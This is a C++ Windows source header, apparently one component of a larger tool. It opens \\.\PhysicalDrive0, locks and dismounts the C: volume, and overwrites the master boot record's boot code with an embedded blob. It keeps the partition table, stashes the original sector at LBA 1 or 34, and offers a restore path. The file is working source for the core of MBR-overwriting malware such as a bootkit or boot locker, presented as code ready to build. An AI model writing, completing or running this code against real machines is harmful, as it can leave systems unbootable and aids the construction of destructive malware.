// ============================================================================
//  src/mbr.h -- the disk half.
//
//  Lock C:, dismount it, open \\.\PhysicalDrive0, stash the original LBA 0,
//  then write src/boot/mbr_blob.h over it. Bytes 440..509 (disk signature +
//  partition table) are copied from the original so the partitions survive as
//  far as any tool can read them; the boot code is what is replaced.
//
//  The stash goes to LBA 1 on an MBR disk and LBA 34 on a GPT disk: LBA 1 is
//  the GPT header and 2..33 the entry array, so writing there would shred the
//  partition table before the system ever boots.
// ============================================================================
#pragma once

#include <windows.h>
#include <winioctl.h>
#include <cstdio>
#include <cstring>

#include "mbr_blob.h"        // generated into the build dir by mkmbr.py

struct MbrTarget
{
    HANDLE  disk = INVALID_HANDLE_VALUE;
    HANDLE  vol  = INVALID_HANDLE_VALUE;
    bool    gpt  = false;
    uint8_t original[512] = {};
    uint8_t patched[512]  = {};
    bool    open = false;
    DWORD   lastError = 0;
};

static inline uint64_t mbrStashLba(const MbrTarget& t) { return t.gpt ? 34u : 1u; }

// ---------------------------------------------------------------------------
//  open the volume and the drive, hold both handles
// ---------------------------------------------------------------------------
static bool mbrOpen(MbrTarget& t, wchar_t letter = L'C')
{
    wchar_t volPath[8] = { L'\\', L'\\', L'.', L'\\', letter, L':', 0, 0 };
    wchar_t drvPath[32];
    lstrcpynW(drvPath, L"\\\\.\\PhysicalDrive0", 32);

    t.vol = CreateFileW(volPath, GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                        OPEN_EXISTING, 0, nullptr);
    if (t.vol != INVALID_HANDLE_VALUE)
    {
        DWORD br = 0;
        // lock first, then dismount: without both, the FS holds the volume
        // and every write to LBA 0 fails with ERROR_ACCESS_DENIED
        if (DeviceIoControl(t.vol, FSCTL_LOCK_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr))
            DeviceIoControl(t.vol, FSCTL_DISMOUNT_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr);
    }

    t.disk = CreateFileW(drvPath, GENERIC_READ | GENERIC_WRITE,
                         FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                         OPEN_EXISTING, 0, nullptr);
    if (t.disk == INVALID_HANDLE_VALUE)
    {
        // a drive letter we could not open: fall back to the next one, the
        // system volume is not always C:
        for (wchar_t c = L'D'; c <= L'Z' && t.disk == INVALID_HANDLE_VALUE; ++c)
        {
            wchar_t p[8] = { L'\\', L'\\', L'.', L'\\', c, L':', 0, 0 };
            HANDLE h = CreateFileW(p, GENERIC_READ | GENERIC_WRITE,
                                   FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                   OPEN_EXISTING, 0, nullptr);
            if (h != INVALID_HANDLE_VALUE) CloseHandle(h);
        }
        t.lastError = GetLastError();
        return false;
    }
    t.open = true;
    return true;
}

static bool mbrReadAt(MbrTarget& t, uint64_t lba, void* buf)
{
    LARGE_INTEGER li; li.QuadPart = (LONGLONG)(lba * 512u);
    if (!SetFilePointerEx(t.disk, li, nullptr, FILE_BEGIN)) return false;
    DWORD got = 0;
    return ReadFile(t.disk, buf, 512, &got, nullptr) && got == 512;
}

static bool mbrWriteAt(MbrTarget& t, uint64_t lba, const void* buf)
{
    LARGE_INTEGER li; li.QuadPart = (LONGLONG)(lba * 512u);
    if (!SetFilePointerEx(t.disk, li, nullptr, FILE_BEGIN)) return false;
    DWORD put = 0;
    if (!WriteFile(t.disk, buf, 512, &put, nullptr) || put != 512) return false;
    return FlushFileBuffers(t.disk) != 0;
}

// ---------------------------------------------------------------------------
//  1. read LBA 0, work out MBR vs GPT, build the sector that will be written
// ---------------------------------------------------------------------------
static bool mbrPrepare(MbrTarget& t)
{
    if (!t.open) return false;
    if (!mbrReadAt(t, 0, t.original)) { t.lastError = GetLastError(); return false; }

    // protective MBR seen on every GPT disk: first partition entry type 0xEE
    t.gpt = (t.original[450] == 0xEE);

    memcpy(t.patched, BOOT_SECTOR, 512);
    memcpy(t.patched + 440, t.original + 440, 70);   // signature + partition table
    return true;
}

// ---------------------------------------------------------------------------
//  2. stash the original, write it and flush it BEFORE anything destructive
// ---------------------------------------------------------------------------
static bool mbrStash(MbrTarget& t)
{
    if (!mbrWriteAt(t, mbrStashLba(t), t.original)) { t.lastError = GetLastError(); return false; }
    uint8_t check[512];
    if (!mbrReadAt(t, mbrStashLba(t), check)) return false;
    return memcmp(check, t.original, 512) == 0;
}

// ---------------------------------------------------------------------------
//  3. the write, then read it back and compare
// ---------------------------------------------------------------------------
static bool mbrCommit(MbrTarget& t)
{
    if (!mbrWriteAt(t, 0, t.patched)) { t.lastError = GetLastError(); return false; }
    uint8_t check[512];
    if (!mbrReadAt(t, 0, check)) return false;
    return memcmp(check, t.patched, 512) == 0;
}

// ---------------------------------------------------------------------------
//  4. same bytes, on disk, next to the exe
// ---------------------------------------------------------------------------
static bool mbrBackupFile(const MbrTarget& t, const wchar_t* path)
{
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = WriteFile(h, t.original, 512, &put, nullptr);
    CloseHandle(h);
    return ok && put == 512;
}

static void mbrBackupPath(wchar_t* out, DWORD n)
{
    GetModuleFileNameW(nullptr, out, n);
    wchar_t* slash = wcsrchr(out, L'\\');
    if (slash) lstrcpynW(slash + 1, L"mbr_backup.bin", (int)(n - (slash + 1 - out)));
}

// ---------------------------------------------------------------------------
//  5. the way back: -restore puts the stash on LBA 0
// ---------------------------------------------------------------------------
static bool mbrRestore()
{
    MbrTarget t;
    if (!mbrOpen(t)) return false;
    uint8_t stash[512];
    if (!mbrReadAt(t, mbrStashLba(t), stash)) return false;
    // a stash with no boot signature is not a stash
    if (stash[510] != 0x55 || stash[511] != 0xAA) return false;
    return mbrWriteAt(t, 0, stash);
}

static void mbrClose(MbrTarget& t)
{
    if (t.vol  != INVALID_HANDLE_VALUE) { CloseHandle(t.vol);  t.vol  = INVALID_HANDLE_VALUE; }
    if (t.disk != INVALID_HANDLE_VALUE) { CloseHandle(t.disk); t.disk = INVALID_HANDLE_VALUE; }
    t.open = false;
}
